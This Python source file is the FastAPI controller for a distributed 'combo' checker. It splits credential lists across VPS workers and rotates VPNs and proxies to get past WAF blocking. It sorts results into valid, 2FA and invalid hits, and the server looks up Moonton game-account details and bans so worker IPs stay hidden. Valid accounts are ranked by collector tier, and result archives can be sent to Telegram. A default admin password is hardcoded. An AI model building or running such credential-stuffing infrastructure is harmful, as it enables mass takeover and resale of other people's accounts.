"""FastAPI Induk server: REST API, rate-limited auth, and 2-way WebSocket hub."""

from __future__ import annotations

import asyncio
import base64
import binascii
import contextlib
import hashlib
import hmac
import io
import logging
import os
import re
import secrets
import shutil
import subprocess
import time
import urllib.error
import urllib.request
import zipfile
from collections import defaultdict, deque
from concurrent.futures import ThreadPoolExecutor
from contextlib import asynccontextmanager

from fastapi import Depends, FastAPI, File, Header, HTTPException, Query, Request, UploadFile, WebSocket, WebSocketDisconnect
from fastapi.responses import FileResponse, PlainTextResponse, Response
from fastapi.staticfiles import StaticFiles
from pydantic import BaseModel, Field

from induk.backup import export_induk_bundle, restore_induk_bundle
from induk.combo_split import assign_per_vps, clean_combos, extract_done_keys_from_texts, filter_remaining_combos, split_combos
from induk.db import IndukDB
from induk.provisioner import UnsupportedOSError, provision_via_ssh, render_bootstrap_script
from induk.vpn_pool import build_vpn_tarball, interleave_and_shard, scan_vpn_folders

LOG = logging.getLogger("ufasproxy.induk")


class _RateLimiter:
    """Bounded in-memory sliding-window auth failure limiter (max 10 failures / 60s per IP)."""

    def __init__(self, max_fails: int = 10, window_s: float = 60.0, max_ips: int = 2048) -> None:
        self.max_fails = max_fails
        self.window_s = window_s
        self.max_ips = max_ips
        self._fails: dict[str, deque[float]] = defaultdict(deque)

    def _prune(self, ip: str, now: float) -> deque[float]:
        q = self._fails[ip]
        cut = now - self.window_s
        while q and q[0] < cut:
            q.popleft()
        return q

    def check(self, ip: str) -> None:
        now = time.monotonic()
        if ip in self._fails and len(self._prune(ip, now)) >= self.max_fails:
            raise HTTPException(status_code=429, detail="Too many failed auth attempts")

    def record_fail(self, ip: str) -> None:
        now = time.monotonic()
        if len(self._fails) >= self.max_ips and ip not in self._fails:
            cut = now - self.window_s
            stale = [k for k, q in self._fails.items() if not q or q[-1] < cut]
            for k in stale[: self.max_ips // 2]:
                self._fails.pop(k, None)
            if len(self._fails) >= self.max_ips:
                self._fails.pop(next(iter(self._fails)), None)
        self._prune(ip, now).append(now)

    def reset(self, ip: str) -> None:
        self._fails.pop(ip, None)


class Hub:
    """Manages active 2-way WebSocket connections for worker agents and browser UI clients."""

    def __init__(self) -> None:
        self.agent_sockets: dict[str, WebSocket] = {}
        self.ui_sockets: set[WebSocket] = set()

    async def push_to_agent(self, vps_id: str, message: dict) -> bool:
        ws = self.agent_sockets.get(vps_id)
        if ws is None:
            return False
        try:
            await asyncio.wait_for(ws.send_json(message), timeout=5.0)
            return True
        except Exception:
            if self.agent_sockets.get(vps_id) is ws:
                self.agent_sockets.pop(vps_id, None)
            return False

    async def broadcast_ui(self, event: dict) -> None:
        dead: list[WebSocket] = []
        for ws in list(self.ui_sockets):
            try:
                await asyncio.wait_for(ws.send_json(event), timeout=3.0)
            except Exception:
                dead.append(ws)
        for ws in dead:
            self.ui_sockets.discard(ws)

    async def close_all(self) -> None:
        for ws in list(self.agent_sockets.values()) + list(self.ui_sockets):
            try:
                await ws.close(code=1001)
            except Exception:
                pass
        self.agent_sockets.clear()
        self.ui_sockets.clear()


_VPS_ID_PAT = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,63}\Z")
_VPS_ID_RE = r"^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$"
_ALLOWED_COMMANDS = {
    "START", "STOP", "RESTART", "ROTATE_VPN", "SYNC_VPN", "UPDATE_CODE", "BENCHMARK", "SET_INDUK",
    "COLLECT_OUTPUTS", "CLEAR_OUTPUTS", "RESTORE_OUTPUTS",
}


def _validate_safe_id(val: str, label: str = "id") -> str:
    s = (val or "").strip()
    if not _VPS_ID_PAT.match(s) or ".." in s:
        raise HTTPException(status_code=422, detail=f"Invalid {label}: {val!r}")
    return s


class RegisterNodeBody(BaseModel):
    vps_id: str = Field(min_length=1, max_length=64, pattern=_VPS_ID_RE)
    name: str = ""
    default_workers: int = Field(default=4, ge=1, le=30)
    os_info: str = ""


class BulkCommandBody(BaseModel):
    vps_ids: list[str]
    type: str
    payload: dict = Field(default_factory=dict)


class HitsBatchBody(BaseModel):
    job_id: str
    hit_type: str = "VALID"
    lines: list[str] = Field(default_factory=list)


class RegisterJobBody(BaseModel):
    job_id: str
    filename: str = ""


class LookupValidBody(BaseModel):
    guid: int = Field(ge=1, le=9223372036854775807)
    session: str = Field(min_length=1, max_length=512)
    upas: str = Field(default="", max_length=256)


class CheckedResultsBody(BaseModel):
    vps_ids: list[str]
    scope: str = "latest"  # "latest" | "all"


class OutputZipBody(BaseModel):
    vps_ids: list[str] = Field(default_factory=list)


class ClearOutputsBody(BaseModel):
    vps_ids: list[str] = Field(default_factory=list)
    clear_server: bool = True
    stop_running: bool = False
    mode: str = "valid"  # "valid" | "all"


class GatewayReleaseBody(BaseModel):
    lease_id: str = ""
    all: bool = False


_COLLECTOR_TIERS = (
    ("01_world_collector.txt", "World Collector"),
    ("02_mega_collector.txt", "Mega Collector"),
    ("03_exalted_collector.txt", "Exalted Collector"),
    ("04_renowned_collector.txt", "Renowned Collector"),
    ("05_expert_collector.txt", "Expert Collector"),
    ("06_seasoned_collector.txt", "Seasoned Collector"),
    ("07_junior_collector.txt", "Junior Collector"),
    ("08_amateur_collector.txt", "Amateur Collector"),
    ("09_collector.txt", "Collector (<1k)"),
    ("10_belum_buat_karakter.txt", "No Character"),
)


def _infer_tier_bucket(card: str) -> str:
    low = ""
    for ln in card.splitlines():
        if ln.lstrip().lower().startswith("collector"):
            low = ln.lower()
            break
    chk = low or card.lower()
    if "no role" in chk or "no character" in chk or "belum" in chk:
        return "10_belum_buat_karakter.txt"
    for fname, label in _COLLECTOR_TIERS[:8]:
        if label.lower() in low:
            return fname
    return "09_collector.txt"


class VpnDistributeBody(BaseModel):
    vps_ids: list[str]
    folders: list[str] = Field(default_factory=list)
    sync_now: bool = True


class JobDispatchBody(BaseModel):
    vps_ids: list[str]
    mode: str = "split"  # "split" | "per_vps" | "local"
    split_strategy: str = "weighted"  # "even" | "weighted"
    combo_text: str = ""
    local_combo_path: str = ""
    per_vps_combos: dict[str, str] = Field(default_factory=dict)
    per_vps_filenames: dict[str, str] = Field(default_factory=dict)
    args: list[str] = Field(default_factory=list)
    workers: int | str = "auto"  # "auto" (or 0) | 1..30
    two_tab: bool | None = None
    filename: str = ""
    distribute_vpn: bool = False
    vpn_folders: list[str] = Field(default_factory=list)


class ProvisionBody(BaseModel):
    vps_id: str = Field(min_length=1, max_length=64, pattern=_VPS_ID_RE)
    name: str = ""
    mode: str = "ssh"  # "ssh" | "bootstrap"
    host: str = ""
    port: int = Field(default=22, ge=1, le=65535)
    username: str = "root"
    password: str = ""
    private_key: str = ""
    induk_url: str = ""
    repo_url: str = "https://github.com/lilvoda/ufasproxy.git"
    pointer_url: str = ""
    ufasproxy_url: str = ""
    ufasproxy_token: str = ""
    replace_state: bool = False
    auto_resume: bool = True


class ReplaceVpsBody(BaseModel):
    name: str = ""
    host: str = ""
    port: int = Field(default=22, ge=1, le=65535)
    username: str = "root"
    password: str = ""
    private_key: str = ""
    induk_url: str = ""
    repo_url: str = "https://github.com/lilvoda/ufasproxy.git"
    pointer_url: str = ""
    ufasproxy_url: str = ""
    ufasproxy_token: str = ""
    auto_resume: bool = True


_BOOL_CHECKER_FLAGS = {
    "--two-tab",
    "--no-two-tab",
    "--skip-ovpn-test",
    "--retest-ovpn",
    "--no-vpn-ip-check",
    "--no-proxy",
    "--headless",
    "--no-headless",
    "--debug",
    "--ascii",
}
_VAL_CHECKER_FLAGS = {
    "--workers",
    "--tabs",
    "--browsers",
    "--vpn-api-url",
    "--vpn-waf-threshold",
    "--waf-cooldown",
    "--vpn-rotate-every",
}


def _validate_flag_value(flag: str, val: str) -> None:
    if not val or val.startswith("-"):
        raise HTTPException(status_code=400, detail=f"{flag} requires a non-flag value")
    if flag == "--vpn-api-url":
        if not val.startswith(("http://", "https://")):
            raise HTTPException(status_code=400, detail="--vpn-api-url must start with http:// or https://")
    elif flag == "--workers":
        if val != "auto":
            try:
                w = int(val)
                if not (1 <= w <= 30):
                    raise ValueError
            except ValueError as exc:
                raise HTTPException(status_code=400, detail="--workers must be 1..30 or auto") from exc
    elif flag == "--tabs":
        try:
            t_n = int(val)
            if not (0 <= t_n <= 3):
                raise ValueError
        except ValueError as exc:
            raise HTTPException(status_code=400, detail="--tabs must be 0..3") from exc
    elif flag == "--browsers":
        try:
            b_n = int(val)
            if not (0 <= b_n <= 8):
                raise ValueError
        except ValueError as exc:
            raise HTTPException(status_code=400, detail="--browsers must be 0..8") from exc
    elif flag in ("--vpn-waf-threshold", "--vpn-rotate-every"):
        try:
            n = int(val)
            if n < 0 or n > 10000:
                raise ValueError
        except ValueError as exc:
            raise HTTPException(status_code=400, detail=f"{flag} must be a valid integer") from exc
    elif flag == "--waf-cooldown":
        try:
            f = float(val)
            if not (1.0 <= f <= 600.0):
                raise ValueError
        except ValueError as exc:
            raise HTTPException(status_code=400, detail="--waf-cooldown must be 1..600") from exc


def _validate_checker_args(raw_args: list[str]) -> list[str]:
    clean: list[str] = []
    pending_flag = ""
    for tok in raw_args:
        s = str(tok).strip()
        if not s:
            continue
        if pending_flag:
            _validate_flag_value(pending_flag, s)
            clean.append(s)
            pending_flag = ""
            continue
        if not s.startswith("-"):
            raise HTTPException(status_code=400, detail=f"Unexpected positional arg: {s}")
        flag, has_eq, val = s.partition("=")
        if flag in _BOOL_CHECKER_FLAGS:
            if has_eq:
                raise HTTPException(status_code=400, detail=f"{flag} does not take a value")
            clean.append(flag)
        elif flag in _VAL_CHECKER_FLAGS:
            if has_eq:
                _validate_flag_value(flag, val)
                clean.append(s)
            else:
                clean.append(flag)
                pending_flag = flag
        else:
            raise HTTPException(status_code=400, detail=f"Disallowed checker flag: {flag}")
    if pending_flag:
        raise HTTPException(status_code=400, detail=f"{pending_flag} requires a value")
    return clean


class MigrateIndukBody(BaseModel):
    new_induk_url: str = ""
    new_ufasproxy_url: str = ""
    vps_ids: list[str] = Field(default_factory=list)


class LoginBody(BaseModel):
    username: str = ""
    password: str = ""


def _client_ip(request: Request) -> str:
    return request.client.host if request.client else "unknown"


def _bearer_token(auth_header: str | None) -> str:
    if not auth_header:
        return ""
    parts = auth_header.split(None, 1)
    if len(parts) == 2 and parts[0].lower() == "bearer":
        return parts[1].strip()
    return ""


_OUTPUT_RESULT_FILES = ("hit_valid.txt", "hit_2fa.txt", "invalid.txt", "err.txt", "full_info_upas_valid.txt")
_OUTPUT_ALLOWED_FILES = _OUTPUT_RESULT_FILES + (".done_valid.txt",)
_SAFE_COLLECTOR_TXT_RE = re.compile(r"^full_info_by_collector/[A-Za-z0-9._-]{1,64}\.txt\Z")


def _is_allowed_output_entry(name: str) -> bool:
    norm = (name or "").replace("\\", "/")
    if norm != name or ".." in norm or norm.startswith("/"):
        return False
    return norm in _OUTPUT_ALLOWED_FILES or bool(_SAFE_COLLECTOR_TXT_RE.match(norm))


def _is_allowed_archive_entry(name: str) -> bool:
    norm = (name or "").replace("\\", "/")
    if norm != name or ".." in norm or norm.startswith("/") or "/" not in norm:
        return False
    folder, rest = norm.split("/", 1)
    return bool(_VPS_ID_PAT.match(folder)) and _is_allowed_output_entry(rest)


_MAX_ZIP_UPLOAD_BYTES = 100 * 1024 * 1024
_MAX_ZIP_ENTRY_BYTES = 50 * 1024 * 1024
_MAX_ZIP_TOTAL_UNCOMPRESSED = 250 * 1024 * 1024


def _validate_and_read_output_zip(raw: bytes, entry_checker=_is_allowed_output_entry) -> dict[str, str]:
    if len(raw) > _MAX_ZIP_UPLOAD_BYTES:
        raise ValueError(f"Output zip too large (>{_MAX_ZIP_UPLOAD_BYTES} bytes)")
    parsed: dict[str, str] = {}
    total_uncompressed = 0
    with zipfile.ZipFile(io.BytesIO(raw), "r") as zf:
        for info in zf.infolist():
            if ((info.external_attr >> 16) & 0o170000) == 0o120000:
                raise ValueError(f"Symlink entry not allowed: {info.filename}")
            if not entry_checker(info.filename):
                raise ValueError(f"Disallowed entry in output zip: {info.filename}")
            if info.file_size > _MAX_ZIP_ENTRY_BYTES:
                raise ValueError(f"Zip entry too large: {info.filename}")
            total_uncompressed += info.file_size
            if total_uncompressed > _MAX_ZIP_TOTAL_UNCOMPRESSED:
                raise ValueError("Zip uncompressed payload too large")
        total_read = 0
        for info in zf.infolist():
            chunks: list[bytes] = []
            read_so_far = 0
            with zf.open(info, "r") as zmember:
                while True:
                    blk = zmember.read(65536)
                    if not blk:
                        break
                    read_so_far += len(blk)
                    total_read += len(blk)
                    if read_so_far > _MAX_ZIP_ENTRY_BYTES or total_read > _MAX_ZIP_TOTAL_UNCOMPRESSED:
                        raise ValueError(f"Zip bomb detected in {info.filename}")
                    chunks.append(blk)
            parsed[info.filename] = b"".join(chunks).decode("utf-8", errors="ignore")
    return parsed


def _send_telegram_zip_sync(
    tg_token: str, tg_chat_id: str, filename: str, zip_bytes: bytes, caption: str
) -> dict:
    boundary = f"----ufpBoundary{secrets.token_hex(8)}"
    parts: list[bytes] = []
    for k, v in (("chat_id", tg_chat_id), ("caption", caption)):
        parts.append(
            f"--{boundary}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{v}\r\n".encode("utf-8")
        )
    parts.append(
        (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="document"; filename="{filename}"\r\n'
            f"Content-Type: application/zip\r\n\r\n"
        ).encode("utf-8")
        + zip_bytes
        + b"\r\n"
    )
    parts.append(f"--{boundary}--\r\n".encode("utf-8"))
    body = b"".join(parts)
    req = urllib.request.Request(
        f"https://api.telegram.org/bot{tg_token}/sendDocument",
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=25.0) as resp:
        import json as _json

        return _json.loads(resp.read().decode("utf-8", "replace"))


def create_app(
    db_path: str | None = None,
    api_key: str | None = None,
    data_dir: str | None = None,
    repo_dir: str | None = None,
    username: str | None = None,
    password: str | None = None,
    tg_token: str | None = None,
    tg_chat_id: str | None = None,
) -> FastAPI:
    base_data = os.path.abspath(data_dir or os.environ.get("INDUK_DATA_DIR", "induk_data"))
    resolved_db = db_path or os.environ.get("INDUK_DB_PATH") or os.path.join(base_data, "induk.db")
    resolved_repo = os.path.abspath(repo_dir or os.environ.get("INDUK_REPO_DIR", os.getcwd()))
    resolved_user = username if username is not None else (os.environ.get("INDUK_USER") or "lilvoda")
    resolved_pass = password if password is not None else (os.environ.get("INDUK_PASS") or "adminvoda@")
    resolved_key = api_key if api_key is not None else os.environ.get("INDUK_API_KEY", "")
    resolved_tg_tok = (
        tg_token
        if tg_token is not None
        else (os.environ.get("INDUK_TG_TOKEN") or os.environ.get("UFASPROXY_TG_TOKEN") or "")
    ).strip()
    resolved_tg_chat = (
        tg_chat_id
        if tg_chat_id is not None
        else (os.environ.get("INDUK_TG_CHAT_ID") or os.environ.get("UFASPROXY_TG_CHAT_ID") or "")
    ).strip()
    offline_s = float(os.environ.get("INDUK_OFFLINE_S", "45.0"))
    stall_s = float(os.environ.get("INDUK_STALL_S", "180.0"))

    db = IndukDB(resolved_db)
    hub = Hub()
    limiter = _RateLimiter()
    agent_limiter = _RateLimiter()
    ws_tickets: dict[str, float] = {}
    revoked_ui_tokens: dict[str, float] = {}
    _ui_sign_key = hashlib.sha256(f"{resolved_user}\0{resolved_pass}\0{resolved_key}\0ufasproxy-ui".encode("utf-8")).digest()
    ssh_tasks: set[asyncio.Task[None]] = set()
    prov_jobs: dict[str, dict] = {}
    job_locks: dict[str, asyncio.Lock] = {}
    _lookup_state: dict[str, object] = {"exec": None, "dm": None, "closing": False}
    _lookup_init_lock = __import__("threading").Lock()

    def _run_server_valid_lookup(guid: int, sess: str, upas: str) -> dict | None:
        """Execute Moonton game-server info & ban lookup on Induk so worker IPs never connect directly."""
        import sys as _sys

        if resolved_repo and resolved_repo not in _sys.path:
            _sys.path.insert(0, resolved_repo)
        import info as _info_mod

        with _lookup_init_lock:
            dm_inst = _lookup_state["dm"]
            dev_cand = os.path.join(resolved_repo, "devices.txt")
            if not os.path.isfile(dev_cand):
                dev_cand = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "devices.txt")
            if dm_inst is None or (len(getattr(dm_inst, "devices", ())) <= 1 and os.path.isfile(dev_cand)):
                try:
                    dm_inst = _info_mod.DeviceManager(dev_cand)
                except Exception as exc:
                    LOG.warning("server DeviceManager load failed (%s): %s", dev_cand, exc)
                    dm_inst = _info_mod.DeviceManager("")
                _lookup_state["dm"] = dm_inst
        res_info = None
        gfui = getattr(_info_mod, "get_full_upas_info", None)
        gpi = getattr(_info_mod, "get_player_info", None)
        try:
            if gfui is not None:
                res_info = gfui(guid, sess, dm_inst, upas)
            elif gpi is not None:
                res_info = gpi(guid, sess, dm_inst, 5)
        except Exception as exc:
            LOG.warning("server lookup_valid err (guid=%s): %s", guid, exc)
        # get_full_upas_info already checks account ban internally; run standalone ban check only when gfui wasn't available
        if res_info is None and gfui is None:
            cab = getattr(_info_mod, "_check_account_ban", None)
            if cab is not None:
                try:
                    b_ok, bi_fb, _ = cab(guid, sess, dm_inst, "and", time.monotonic() + 5.0)
                    if b_ok:
                        return {"status": "success", "full_data": {"ban_seen": True, "ban_info": bi_fb}}
                except Exception:
                    pass
        return res_info

    def _get_job_lock(jid: str) -> asyncio.Lock:
        lk = job_locks.get(jid)
        if lk is None:
            if len(job_locks) >= 256:
                for k in list(job_locks.keys())[:128]:
                    if not job_locks[k].locked():
                        job_locks.pop(k, None)
            lk = asyncio.Lock()
            job_locks[jid] = lk
        return lk

    @asynccontextmanager
    async def lifespan(app: FastAPI):
        os.makedirs(base_data, exist_ok=True)
        await db.init()
        try:
            yield
        finally:
            for t in list(ssh_tasks):
                t.cancel()
            if ssh_tasks:
                await asyncio.gather(*ssh_tasks, return_exceptions=True)
            with _lookup_init_lock:
                _lookup_state["closing"] = True
                lexec = _lookup_state.get("exec")
                _lookup_state["exec"] = None
            if isinstance(lexec, ThreadPoolExecutor):
                lexec.shutdown(wait=False, cancel_futures=True)
            await hub.close_all()
            await db.close()

    app = FastAPI(title="ufasproxy Induk Controller", lifespan=lifespan)
    app.state.db = db
    app.state.hub = hub
    app.state.data_dir = base_data
    app.state.repo_dir = resolved_repo
    app.state.api_key = resolved_key
    app.state.username = resolved_user

    def _verify_credentials(user: str, pw: str) -> bool:
        if not (resolved_user and resolved_pass):
            return False
        u_ok = hmac.compare_digest(user.encode("utf-8"), resolved_user.encode("utf-8"))
        p_ok = hmac.compare_digest(pw.encode("utf-8"), resolved_pass.encode("utf-8"))
        return bool(u_ok & p_ok)

    def _basic_auth_ok(auth_header: str | None) -> bool:
        if not auth_header:
            return False
        parts = auth_header.split(None, 1)
        if len(parts) != 2 or parts[0].lower() != "basic":
            return False
        try:
            decoded = base64.b64decode(parts[1].strip(), validate=True).decode("utf-8")
        except (binascii.Error, UnicodeDecodeError):
            return False
        if ":" not in decoded:
            return False
        u, p = decoded.split(":", 1)
        return _verify_credentials(u, p)

    def _issue_ui_token(ttl_s: float = 86400.0) -> str:
        exp = int(time.time() + ttl_s)
        payload = f"{exp}.{secrets.token_hex(8)}"
        sig = hmac.new(_ui_sign_key, payload.encode("ascii"), hashlib.sha256).hexdigest()
        return f"{payload}.{sig}"

    def _verify_ui_token(tok: str | None) -> bool:
        if not tok or tok in revoked_ui_tokens:
            return False
        parts = tok.split(".")
        if len(parts) != 3 or not parts[0].isdigit() or not parts[1] or not parts[2]:
            return False
        if int(parts[0]) <= int(time.time()):
            return False
        payload = f"{parts[0]}.{parts[1]}".encode("ascii")
        expected_sig = hmac.new(_ui_sign_key, payload, hashlib.sha256).hexdigest()
        return hmac.compare_digest(parts[2], expected_sig)

    async def require_ui_auth(
        request: Request,
        x_api_key: str | None = Header(default=None, alias="X-API-Key"),
        x_ui_token: str | None = Header(default=None, alias="X-UI-Token"),
        authorization: str | None = Header(default=None, alias="Authorization"),
    ) -> None:
        ip = _client_ip(request)
        limiter.check(ip)
        tok = x_ui_token or _bearer_token(authorization)
        tok_ok = _verify_ui_token(tok)
        key_ok = bool(resolved_key and x_api_key and hmac.compare_digest(x_api_key, resolved_key))
        basic_ok = _basic_auth_ok(authorization)
        if not (tok_ok or key_ok or basic_ok):
            limiter.record_fail(ip)
            raise HTTPException(status_code=401, detail="Invalid credentials")
        limiter.reset(ip)

    async def require_agent_auth(
        request: Request,
        authorization: str | None = Header(default=None, alias="Authorization"),
    ) -> str:
        ip = _client_ip(request)
        agent_limiter.check(ip)
        tok = _bearer_token(authorization)
        vps_id = await db.verify_agent_token(tok)
        if not vps_id:
            agent_limiter.record_fail(ip)
            raise HTTPException(status_code=401, detail="Invalid agent token")
        agent_limiter.reset(ip)
        return vps_id

    app.state.require_ui_auth = require_ui_auth
    app.state.require_agent_auth = require_agent_auth

    async def _push_command_to_node(vps_id: str, cmd_type: str, payload: dict) -> dict:
        cmd = await db.enqueue_command(vps_id, cmd_type, payload)
        if await hub.push_to_agent(vps_id, {"type": "command", "command": cmd}):
            await db.mark_delivered([cmd["cmd_id"]])
        return cmd

    app.state.push_command_to_node = _push_command_to_node

    @app.get("/api/v1/health")
    async def health():
        wal = await db.wal_mode()
        return {"ok": True, "db": wal.lower(), "agents_online": len(hub.agent_sockets)}

    @app.post("/api/v1/auth/login")
    async def ui_login(body: LoginBody, request: Request):
        ip = _client_ip(request)
        limiter.check(ip)
        if not _verify_credentials(body.username.strip(), body.password):
            limiter.record_fail(ip)
            raise HTTPException(status_code=401, detail="Invalid username or password")
        limiter.reset(ip)
        tok = _issue_ui_token(86400.0)
        return {"ok": True, "token": tok, "username": resolved_user}

    @app.post("/api/v1/auth/logout")
    async def ui_logout(
        x_ui_token: str | None = Header(default=None, alias="X-UI-Token"),
        authorization: str | None = Header(default=None, alias="Authorization"),
    ):
        tok = x_ui_token or _bearer_token(authorization)
        if tok:
            now = time.time()
            for k in [k for k, exp in revoked_ui_tokens.items() if exp <= now]:
                revoked_ui_tokens.pop(k, None)
            if len(revoked_ui_tokens) >= 128:
                revoked_ui_tokens.pop(next(iter(revoked_ui_tokens)), None)
            revoked_ui_tokens[tok] = now + 86400.0
        return {"ok": True}

    @app.post("/api/v1/ui/ws-ticket", dependencies=[Depends(require_ui_auth)])
    async def issue_ws_ticket():
        now = time.monotonic()
        expired = [k for k, exp in ws_tickets.items() if exp <= now]
        for k in expired:
            ws_tickets.pop(k, None)
        ticket = secrets.token_urlsafe(24)
        ws_tickets[ticket] = now + 30.0
        return {"ticket": ticket}

    _latest_ver_cache: dict = {"ts": 0.0, "val": None}

    def _read_latest_repo_version() -> dict:
        now_m = time.monotonic()
        if _latest_ver_cache["val"] is not None and (now_m - _latest_ver_cache["ts"]) < 15.0:
            return dict(_latest_ver_cache["val"])
        res = {"commit": "", "ts": 0, "subject": ""}
        try:
            rc = subprocess.run(
                ["git", "-c", f"safe.directory={resolved_repo}", "-C", resolved_repo, "log", "-1", "--abbrev=7", "--format=%h|%ct|%s"],
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=2.0,
            )
            if rc.returncode == 0 and "|" in (rc.stdout or ""):
                h, ts_s, subj = (rc.stdout.strip().split("|", 2) + ["", "", ""])[:3]
                res = {"commit": h.strip()[:7], "ts": int(ts_s) if ts_s.isdigit() else 0, "subject": subj.strip()[:80]}
        except Exception:
            pass
        _latest_ver_cache["ts"] = now_m
        _latest_ver_cache["val"] = res
        return dict(res)

    async def _build_snapshot() -> dict:
        nodes, summary = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
        latest = await asyncio.to_thread(_read_latest_repo_version)
        return {"type": "snapshot", "nodes": nodes, "summary": summary, "latest_version": latest}

    async def _broadcast_snapshot() -> None:
        await hub.broadcast_ui(await _build_snapshot())

    @app.get("/api/v1/vps", dependencies=[Depends(require_ui_auth)])
    async def list_vps():
        snap = await _build_snapshot()
        return {"nodes": snap["nodes"], "summary": snap["summary"], "latest_version": snap["latest_version"]}

    @app.post("/api/v1/vps", status_code=201, dependencies=[Depends(require_ui_auth)])
    async def register_vps(body: RegisterNodeBody):
        vid = _validate_safe_id(body.vps_id, "vps_id")
        raw_token = secrets.token_urlsafe(32)
        node = await db.register_node(
            vid, body.name.strip() or vid, body.default_workers, raw_token, os_info=body.os_info
        )
        return {**node, "agent_token": raw_token}

    @app.post("/api/v1/vps/{vps_id}/rotate-token", dependencies=[Depends(require_ui_auth)])
    async def rotate_token(vps_id: str):
        vid = _validate_safe_id(vps_id, "vps_id")
        raw_token = secrets.token_urlsafe(32)
        if not await db.rotate_node_token(vid, raw_token):
            raise HTTPException(status_code=404, detail="VPS not found")
        old_ws = hub.agent_sockets.pop(vid, None)
        if old_ws is not None:
            with contextlib.suppress(Exception):
                await old_ws.close(code=4001)
        return {"vps_id": vid, "agent_token": raw_token}

    @app.delete("/api/v1/vps/{vps_id}", dependencies=[Depends(require_ui_auth)])
    async def remove_vps(vps_id: str):
        vid = _validate_safe_id(vps_id, "vps_id")
        old_ws = hub.agent_sockets.pop(vid, None)
        if old_ws is not None:
            with contextlib.suppress(Exception):
                await old_ws.close(code=4001)
        if not await db.delete_node(vid):
            raise HTTPException(status_code=404, detail="VPS not found")
        with contextlib.suppress(OSError):
            os.remove(os.path.join(base_data, "vps_outputs", f"{vid}.zip"))
        return {"deleted": vid}

    @app.post("/api/v1/commands/bulk", dependencies=[Depends(require_ui_auth)])
    async def bulk_commands(body: BulkCommandBody):
        ctype = body.type.strip().upper()
        if ctype not in _ALLOWED_COMMANDS:
            raise HTTPException(status_code=400, detail=f"Unknown command type: {ctype}")
        nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
        known = {n["vps_id"] for n in nodes}
        unknown = [vid for vid in body.vps_ids if vid not in known]
        if unknown:
            raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")
        queued = [await _push_command_to_node(vid, ctype, body.payload) for vid in body.vps_ids]
        return {"ok": True, "queued": queued}

    @app.get("/api/v1/jobs", dependencies=[Depends(require_ui_auth)])
    async def list_jobs():
        jobs = await db.list_jobs()

        def _annotate() -> None:
            for j in jobs:
                jdir = os.path.join(base_data, "jobs", j["job_id"])
                odir = os.path.join(jdir, "outputs")
                j["outputs_count"] = len(os.listdir(odir)) if os.path.isdir(odir) else 0
                j["tg_sent"] = os.path.isfile(os.path.join(jdir, ".tg_sent"))

        await asyncio.to_thread(_annotate)
        return {"jobs": jobs, "tg_configured": bool(resolved_tg_tok and resolved_tg_chat)}

    _CARD_SEP = "-" * 60
    _CARD_SPLIT_RE = re.compile(r"(?m)^-{20,}\s*$")

    def _split_full_cards(text: str) -> list[str]:
        norm = (text or "").replace("\r\n", "\n").replace("\r", "\n")
        return [blk.strip() for blk in _CARD_SPLIT_RE.split(norm) if blk.strip()]

    def _assemble_result_zip_sync(
        zip_name: str,
        summary_lines: list[str],
        valid_rows: list[dict],
        otp_rows: list[dict],
        zip_paths: list[str],
    ) -> tuple[str, bytes, dict]:
        merged: dict[str, list[str]] = {fn: [] for fn in ("hit_valid.txt", "hit_2fa.txt", "invalid.txt", "err.txt")}
        merged_cards: dict[str, list[str]] = {}
        seen_cards: dict[str, set[str]] = {}
        seen_valid: set[str] = set()
        seen_otp: set[str] = set()
        for row in valid_rows:
            ln = row["raw_line"].strip()
            if ln and ln not in seen_valid:
                seen_valid.add(ln)
                merged["hit_valid.txt"].append(ln)
        for row in otp_rows:
            ln = row["raw_line"].strip()
            if ln and ln not in seen_otp:
                seen_otp.add(ln)
                merged["hit_2fa.txt"].append(ln)

        for zpath in zip_paths:
            if not os.path.isfile(zpath):
                continue
            try:
                with open(zpath, "rb") as f:
                    parsed = _validate_and_read_output_zip(f.read())
                for entry_name, raw_text in parsed.items():
                    if entry_name == ".done_valid.txt":
                        continue
                    if entry_name == "full_info_upas_valid.txt" or entry_name.startswith("full_info_by_collector/"):
                        bucket_list = merged_cards.setdefault(entry_name, [])
                        bucket_seen = seen_cards.setdefault(entry_name, set())
                        for card in _split_full_cards(raw_text):
                            if card not in bucket_seen:
                                bucket_seen.add(card)
                                bucket_list.append(card)
                        continue
                    for ln in raw_text.splitlines():
                        s = ln.strip()
                        if not s:
                            continue
                        if entry_name == "hit_valid.txt":
                            if s in seen_valid:
                                continue
                            seen_valid.add(s)
                        elif entry_name == "hit_2fa.txt":
                            if s in seen_otp:
                                continue
                            seen_otp.add(s)
                        merged[entry_name].append(s)
            except Exception:
                continue

        counts = {fn: len(lines) for fn, lines in merged.items()}
        full_count = len(merged_cards.get("full_info_upas_valid.txt") or [])
        summary_txt = "\n".join(
            [
                *summary_lines,
                f"Valid    : {counts['hit_valid.txt']}",
                f"Full Info: {full_count}",
                f"2FA/OTP  : {counts['hit_2fa.txt']}",
                f"Invalid  : {counts['invalid.txt']}",
                f"Error    : {counts['err.txt']}",
            ]
        ) + "\n"
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("summary.txt", summary_txt.encode("utf-8"))
            for fn in ("hit_valid.txt", "hit_2fa.txt", "invalid.txt", "err.txt"):
                if merged[fn]:
                    zf.writestr(fn, ("\n".join(merged[fn]) + "\n").encode("utf-8"))
            for entry_name in sorted(merged_cards.keys()):
                cards = merged_cards[entry_name]
                if cards:
                    body = f"\n\n{_CARD_SEP}\n\n".join(cards) + f"\n\n{_CARD_SEP}\n"
                    zf.writestr(entry_name, body.encode("utf-8"))
        return zip_name, buf.getvalue(), counts

    async def _build_job_zip(job_id: str) -> tuple[str, bytes, dict]:
        job = await db.get_job(job_id)
        if not job:
            raise HTTPException(status_code=404, detail=f"Job not found: {job_id}")
